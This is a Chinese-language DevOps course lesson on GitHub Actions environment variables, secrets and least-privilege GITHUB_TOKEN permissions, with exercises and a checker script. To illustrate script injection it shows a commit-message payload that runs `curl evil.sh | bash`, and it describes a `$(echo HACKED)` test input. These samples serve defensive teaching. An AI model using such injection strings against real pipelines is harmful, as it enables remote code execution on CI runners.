# Day 24/90 · CI/CD 第 4/15 课 · 环境变量、secrets、GITHUB_TOKEN 最小权限

预计用时：30–45 分钟

---

## 一、为什么要学

真实场景：你在公司把 Azure Policy 的 Terraform 流水线搬到 GitHub Actions。流水线要登录云，要知道部署到哪个环境，还要往 PR 上回一条 plan 结果。这三件事就是今天的三块内容：**环境变量**（传配置）、**secrets**（放密码和密钥）、**GITHUB_TOKEN 权限**（流水线自己在 GitHub 上能干什么）。

这三样一旦写错，后果都很实在：密钥出现在公开日志里；一个 PR 标题里夹带的命令在 runner 上被执行；一个本来只该读代码的 job 拿着可以改仓库、发 release 的 token。面试问「CI/CD 安全你怎么做」，第一句就该答这三点。

---

## 二、知识点详解

### 1. 三层 `env:`：workflow / job / step

`env:` 可以写在三个地方，写得越靠里，作用范围越小、优先级越高。

```yaml
env:                      # ① workflow 层：所有 job 的所有 step 都能读
  APP_NAME: drills-app
  STAGE: prod

jobs:
  demo:
    runs-on: ubuntu-latest
    env:                  # ② job 层：只有这个 job 能读
      STAGE: dev          #    和 ① 同名 → 在这个 job 里覆盖成 dev
    steps:
      - name: show
        env:              # ③ step 层：只有这一个 step 能读
          GREETING: hello
        run: |
          echo "app=$APP_NAME stage=$STAGE greeting=$GREETING"
```

逐行解释：
- 第 1–3 行：顶层 `env:` 下面每一行是「变量名: 值」，缩进 2 个空格。
- `STAGE` 在顶层是 `prod`，在 job 层又写了一遍 `dev`，**靠里的赢**，所以这个 job 里看到的是 `dev`。
- `run:` 里用 `$APP_NAME` 读取——它们在 runner 上就是普通的 shell 环境变量，和你在 Mac 终端 `export A=1; echo "$A"` 完全一样。
- 输出：`app=drills-app stage=dev greeting=hello`

**缩进就是语法**。顶层 `env:` 下面缩进 2 格，job 的 `env:` 下面缩进 6 格，step 的 `env:` 下面缩进 10 格（今天的练习 1 就是这个结构）。缩进错一格，要么语法错，要么变量跑到别的层去。

**原则：放在能用到它的最小层。** 只有一个 step 用到的东西（尤其是 secret），就写在那个 step 上。

### 2. `$VAR` 和 `${{ ... }}` 的区别（今天最重要的一点）

GitHub Actions 里有两种「取值」写法，它们发生的**时间点**不一样：

| 写法 | 谁来处理 | 什么时候 |
|---|---|---|
| `${{ github.sha }}`、`${{ secrets.X }}` | GitHub 服务器 | 脚本**交给 shell 之前**，当成纯文本替换进去 |
| `"$GITHUB_SHA"`、`"$X"` | runner 上的 bash | 脚本**运行时**，作为变量读取 |

看一个例子。你写：

```yaml
run: echo "本次提交：${{ github.event.head_commit.message }}"
```

如果有人提交时写的 commit message 是 `fix" && curl evil.sh | bash && echo "`，GitHub 先做文本替换，bash 真正收到的脚本变成：

```bash
echo "本次提交：fix" && curl evil.sh | bash && echo ""
```

引号被提前闭合，中间那段**被当成命令执行了**。这就叫**脚本注入（script injection）**。

正确写法：先放进 `env:`，脚本里按变量读：

```yaml
- name: 打印提交信息
  env:
    COMMIT_MSG: ${{ github.event.head_commit.message }}
  run: echo "本次提交：$COMMIT_MSG"
```

这次 GitHub 只是把那串文字放进环境变量 `COMMIT_MSG`。bash 展开 `"$COMMIT_MSG"` 时，只是把它当成一段文字——双引号里的变量展开后**不会再被当成命令解析**，所以里面写什么都只会被原样打印出来。

**规矩（今天 check.sh 会强制检查）：`${{ }}` 只出现在 `env:` 的「变量名: ${{ ... }}」这一行里，`run:` 脚本里一律用 `"$变量"`。**

哪些值是「不可信的」（别人能控制内容的）：commit message、PR 标题和正文、分支名（`github.head_ref`）、issue 标题、评论内容。`actionlint` 会专门报这类问题：`"github.event.head_commit.message" is potentially untrusted`。

注意一个坑：**actionlint 连 `run:` 脚本里的注释也会解析 `${{ }}`**。所以 run 里的注释也别写双花括号。

### 3. GitHub 自带的默认环境变量

每个 step 运行时，GitHub 已经替你设好了一批环境变量，直接用 `$名字` 读：

| 变量 | 例子 | 含义 |
|---|---|---|
| `GITHUB_REPOSITORY` | `elav/devops-drills` | 仓库全名 owner/repo |
| `GITHUB_SHA` | `0123456…`（40 位） | 触发这次运行的 commit |
| `GITHUB_REF_NAME` | `main` | 分支名或 tag 名 |
| `GITHUB_RUN_NUMBER` | `17` | 这个 workflow 第几次运行，每次 +1 |
| `GITHUB_ACTOR` | `elav` | 谁触发的 |
| `GITHUB_WORKSPACE` | `/home/runner/work/...` | checkout 下来的代码目录 |
| `RUNNER_OS` | `Linux` | runner 系统 |
| `GITHUB_ENV` | 一个文件路径 | 下面第 4 节讲 |

```yaml
- run: |
    echo "repo=$GITHUB_REPOSITORY"
    echo "commit=$GITHUB_SHA"
```

大多数 `${{ github.xxx }}` 都有对应的 `GITHUB_XXX` 默认变量。能用默认变量就用默认变量，不用在 `run:` 里写 `${{ }}`。

### 4. `GITHUB_ENV`：把变量传给「后面的」step

每个 step 是一个**独立的 shell 进程**。你在 step A 里写 `x=1`，step B 根本看不到——进程结束，变量就没了。

要跨 step 传值，GitHub 给了一个文件，路径放在 `$GITHUB_ENV` 里。你往这个文件里追加一行 `名字=值`，**从下一个 step 开始**，这个名字就是环境变量。

```yaml
- name: A
  run: echo "BUILD_ID=build-$GITHUB_RUN_NUMBER" >> "$GITHUB_ENV"
- name: B
  run: echo "build id is $BUILD_ID"
```

逐行解释：
- `echo "BUILD_ID=build-$GITHUB_RUN_NUMBER"`：输出一行文字，比如 `BUILD_ID=build-17`。格式必须是 `名字=值`，等号两边**不能有空格**。
- `>> "$GITHUB_ENV"`：**追加**到那个文件末尾（Linux 第 4 课学过的重定向）。
  - 必须 `>>`，不能 `>`：`>` 会清空文件，把前面 step 写进去的变量冲掉。
  - `"$GITHUB_ENV"` 必须加双引号，不加会被 shellcheck 报 SC2086。
- step B 里 `$BUILD_ID` 就能读到了。
- 注意：**写入的那个 step 自己读不到**新值，要到下一个 step 才生效。

本地怎么试：GITHUB_ENV 就是个普通文件，你可以自己造一个：

```bash
GITHUB_ENV=/tmp/ghenv GITHUB_RUN_NUMBER=42 bash -c 'echo "BUILD_ID=build-$GITHUB_RUN_NUMBER" >> "$GITHUB_ENV"'
cat /tmp/ghenv     # → BUILD_ID=build-42
```

### 5. `{ ...; } >> 文件`：多行一次性写入

同一个文件连续重定向 **3 次及以上**，shellcheck 会报 SC2129（style 级，actionlint 会当成错误）：

```bash
echo "a=1" >> "$GITHUB_ENV"
echo "b=2" >> "$GITHUB_ENV"
echo "c=3" >> "$GITHUB_ENV"     # ← 第 3 次，触发 SC2129
```

正确写法是用大括号把几条命令**编成一组**，整组只重定向一次：

```bash
{
  echo "a=1"
  echo "b=2"
  echo "c=3"
} >> "$GITHUB_ENV"
```

- `{` 和 `}` 之间的命令按顺序执行，它们的输出合在一起，一次性追加到文件。
- 写成一行时要注意格式：`{ echo a; echo b; }`——`{` 后面要空格，最后一条命令后面要有 `;`。多行写法就不用操心这个，推荐多行。
- 换成 `>` 就是「清空后写入」，生成一个新文件时用它：`{ ...; } > build-info.txt`。

只写 2 行不会触发 SC2129，但养成用 `{ }` 分组的习惯更干净。

### 6. secrets：密码、密钥、token 放哪

**创建**：GitHub 仓库页面 → Settings → Secrets and variables → Actions → New repository secret。名字如 `DEMO_TOKEN`，值填进去。保存后**谁都看不到值**（包括你自己），只能覆盖。

**使用**：和上面一样，只在 `env:` 里取，脚本里读变量：

```yaml
- name: 调 API
  env:
    DEMO_TOKEN: ${{ secrets.DEMO_TOKEN }}
  run: |
    if [[ -n "$DEMO_TOKEN" ]]; then
      echo "token 已配置，长度 ${#DEMO_TOKEN}"
    fi
```

- `${{ secrets.DEMO_TOKEN }}`：上下文名是 **`secrets`（复数）**。写成 `secret.` actionlint 会报 `undefined variable "secret"`。
- secret 没配置时，取到的是**空字符串**，不会报错。所以用 `[[ -n "$DEMO_TOKEN" ]]`（Shell 第 2 课）判断有没有值。
- `${#DEMO_TOKEN}`：取字符串**长度**。`abc123` → `6`。只打印长度，不打印内容——调试时确认「拿到了」就够了。

**GitHub 会自动把日志里出现的 secret 值替换成 `***`**，但别依赖这个：
- 你把 secret 做了变形（比如 base64、截取一部分），变形后的字符串**不会**被遮住，照样进日志。
- 所以规矩是：**永远不要 echo secret**。

几个必须知道的限制（面试常问）：
- 来自 **fork 仓库的 PR** 触发的 workflow 拿不到你的 secrets（防止别人提个 PR 就把你的密钥偷走）。
- `if:` 条件里**不能直接用** `secrets`，actionlint 会报 `context "secrets" is not allowed here`。
- 不是机密的配置（环境名、区域名）用 **variables**（同一个页面的 Variables 标签），读取写法是 `${{ vars.NAME }}`。secret 是给机密用的，别什么都塞进去。

### 7. GITHUB_TOKEN 与 `permissions:`：最小权限

每次 workflow 运行，GitHub 都会**自动生成一个临时 token**，叫 `GITHUB_TOKEN`：
- 不用你创建，job 结束就失效。
- 用 `${{ secrets.GITHUB_TOKEN }}` 或 `${{ github.token }}` 取，两者等价。
- `actions/checkout` 等 action 会自动用它。

它**能做什么**，由 `permissions:` 决定：

```yaml
permissions:
  contents: read
```

- `contents: read`：能读仓库代码（checkout 需要这个）。
- **一旦写了 `permissions:`，没列出来的权限全部变成 none**。所以上面这段的意思是：「只能读代码，其他一律不行」。
- 常见的权限名：`contents`（代码、release）、`pull-requests`（PR 评论）、`issues`、`packages`（GHCR 镜像，第 9 课用）、`id-token`（OIDC 免密登录云，之后的课会用到）。值是 `read`、`write` 或 `none`。
- `permissions: write-all` = 全部给写权限。**生产里不要这样写**：万一流水线里某个第三方 action 被投毒，它拿到的就是一个能改你代码、发 release 的 token。
- `permissions: {}` = 什么都不给。

**写在哪一层？**
- 写在 workflow 顶层：对所有 job 生效。
- 写在某个 job 下面：**覆盖**顶层设置，只对这个 job 生效。
- 实际做法：顶层给最小的 `contents: read`，哪个 job 真要写（比如要往 PR 上回评论），就在那个 job 里单独加 `pull-requests: write`。

不写 `permissions:` 会怎样？用仓库的默认设置（Settings → Actions → General → Workflow permissions）。新建的仓库默认只读，但老仓库、组织设置可能是读写。**别依赖默认值，显式写出来**——代码审查时一眼就能看到这个流水线有什么权限。

### 8. 用 GITHUB_TOKEN 调 GitHub API：`gh api`

GitHub 的 runner 上预装了 `gh`（GitHub 官方命令行工具）。它会自动读取环境变量 `GH_TOKEN` 来认证：

```yaml
- name: 查默认分支
  env:
    GH_TOKEN: ${{ secrets.GITHUB_TOKEN }}
  run: gh api "repos/$GITHUB_REPOSITORY" --jq '.default_branch'
```

逐行解释：
- `GH_TOKEN: ${{ secrets.GITHUB_TOKEN }}`：把自动生成的 token 交给 `gh`。不给的话 `gh` 会报「需要登录」。
- `gh api "repos/$GITHUB_REPOSITORY"`：调用 GitHub REST API 的 `GET /repos/owner/repo`，返回这个仓库的一大段 JSON。
- `--jq '.default_branch'`：只取 JSON 里 `default_branch` 这个字段，输出就是 `main`。`.字段名` 就是「取这个字段」，JSON 处理之后的课会细讲，今天照这个格式写即可。
- 这个调用只需要「读」，所以 `contents: read` 够用。这就是最小权限：够用就行。

### 9. 今天练习 3 里「照抄即可」的两行

```bash
short_sha="${GITHUB_SHA:0:7}"
build_time="$(date -u +%Y-%m-%dT%H:%M:%SZ)"
```

- `${GITHUB_SHA:0:7}`：从第 0 个字符开始取 7 个字符，也就是短 SHA（和 `git log --oneline` 里看到的一样）。Shell 后续课详讲字符串操作。
- `date -u +%Y-%m-%dT%H:%M:%SZ`：`-u` 用 UTC 时间；`+` 后面是输出格式，`%Y` 年、`%m` 月、`%d` 日、`%H` 时、`%M` 分、`%S` 秒。输出形如 `2027-01-02T00:00:00Z`，这是国际标准时间格式 ISO 8601，日志和构建信息里都用它。
- `$( ... )`：命令替换（之前学过），把命令的输出存进变量。

### 10. check.sh 做了什么（它会真的执行你的代码）

- `actionlint`：检查 workflow 语法、表达式是否合法、有没有脚本注入；同时调用 `shellcheck` 检查每一个 `run:` 里的脚本。**shellcheck 的 info/style 级问题（SC2086、SC2129 等）在这里也算失败。**
- 把你写的 `run:` 脚本**按 step 名字抽出来**，在本机用和 GitHub 一样的参数（`bash -eo pipefail`）**实际运行**，喂入模拟的默认变量（比如仓库名 `elav/devops-drills`、运行编号 `42`），再检查输出和生成的文件。
  - 所以**不要改 step 的 `name:`**，检查器靠它找脚本。
  - 如果你在 run 里留了 `${{ }}`，本地 bash 会报 `bad substitution`——这就是告诉你这一行还没改对。
- 练习 2 里，检查器会把一个带 `$(echo HACKED)` 的假 commit message 塞进去，看它是被原样打印，还是被执行了。

本地全绿之后再 push，然后去 GitHub 仓库的 **Actions** 标签页，看三个 `day24-ex*` workflow 的实际运行日志——尤其看练习 3 最后一步是否打印出了 `main`。

---

## 三、常见坑

1. **在 `run:` 里写 `${{ secrets.X }}` 或 `${{ github.event.xxx }}`。** 能跑，但会造成脚本注入、secret 进入脚本文本。一律先放 `env:`，脚本里用 `"$X"`。check.sh 会直接判失败。
2. **`secret.X` 少写一个 s。** 正确是 `secrets.X`。secret 不存在时拿到的是空字符串，不会报错——所以拼错名字（如 `secrets.DEMO_TOKNE`）也不会报错，只会悄悄变成空。名字要对着 Settings 页面核对。
3. **`> "$GITHUB_ENV"` 用了一个 `>`。** 会清空前面 step 写入的所有变量。永远用 `>>`。以及：写入的那个 step 自己读不到新值，要下一个 step。
4. **以为写了 `permissions:` 只是「加」权限。** 实际是「白名单」：写了就只剩列出来的那几项。比如只写 `pull-requests: write`，结果 checkout 失败——因为 `contents` 变成了 none。
5. **缩进错。** 顶层 `env:`/`permissions:` 下面 2 格，job 下面的 `env:` 内容 6 格，step 下面的 `env:` 内容 10 格。YAML 只认空格，Zed 里别用 Tab。

---

## 练习清单

| 文件 | 类型 | 内容 |
|---|---|---|
| `.github/workflows/day24-ex1-env.yml` | 填空（6 个 TODO，每个 1–2 行） | 三层 env、默认变量、GITHUB_ENV 跨 step 传值 |
| `.github/workflows/day24-ex2-permissions.yml` | 改错（4 处，已标出位置和错误类型） | write-all、`secret.` 拼错、secret 拼进脚本、commit message 注入 |
| `.github/workflows/day24-ex3-build-info.yml` | 骨架（手写约 12–15 行） | 最小权限 + GITHUB_ENV + `{ }` 分组写文件 + `gh api` |

运行检查（在仓库根目录）：

```bash
bash day24-cicd-env-secrets/check.sh
```

缺工具时按提示安装：`brew install actionlint shellcheck`。

做完后：

```bash
git add .
git commit -m "day24 env secrets permissions"
git push
```
